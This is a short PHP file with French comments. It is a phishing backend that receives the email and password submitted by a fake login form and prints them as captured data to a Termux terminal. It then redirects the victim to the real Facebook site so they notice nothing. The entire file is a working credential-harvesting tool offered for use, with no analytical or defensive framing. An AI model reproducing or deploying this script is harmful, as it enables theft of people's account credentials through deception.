<?php
// On récupère les données envoyées par le formulaire
$email = $_POST['email'];
$pass = $_POST['password'];

// On affiche les données directement dans ton terminal Termux
echo "\n[!] DONNÉES CAPTURÉES [!]\n";
echo "Email : " . $email . "\n";
echo "Password : " . $pass . "\n";
echo "--------------------------\n";

// On redirige ensuite l'utilisateur vers le vrai site pour qu'il ne se doute de rien
header("Location: https://www.facebook.com");
exit();
?>0

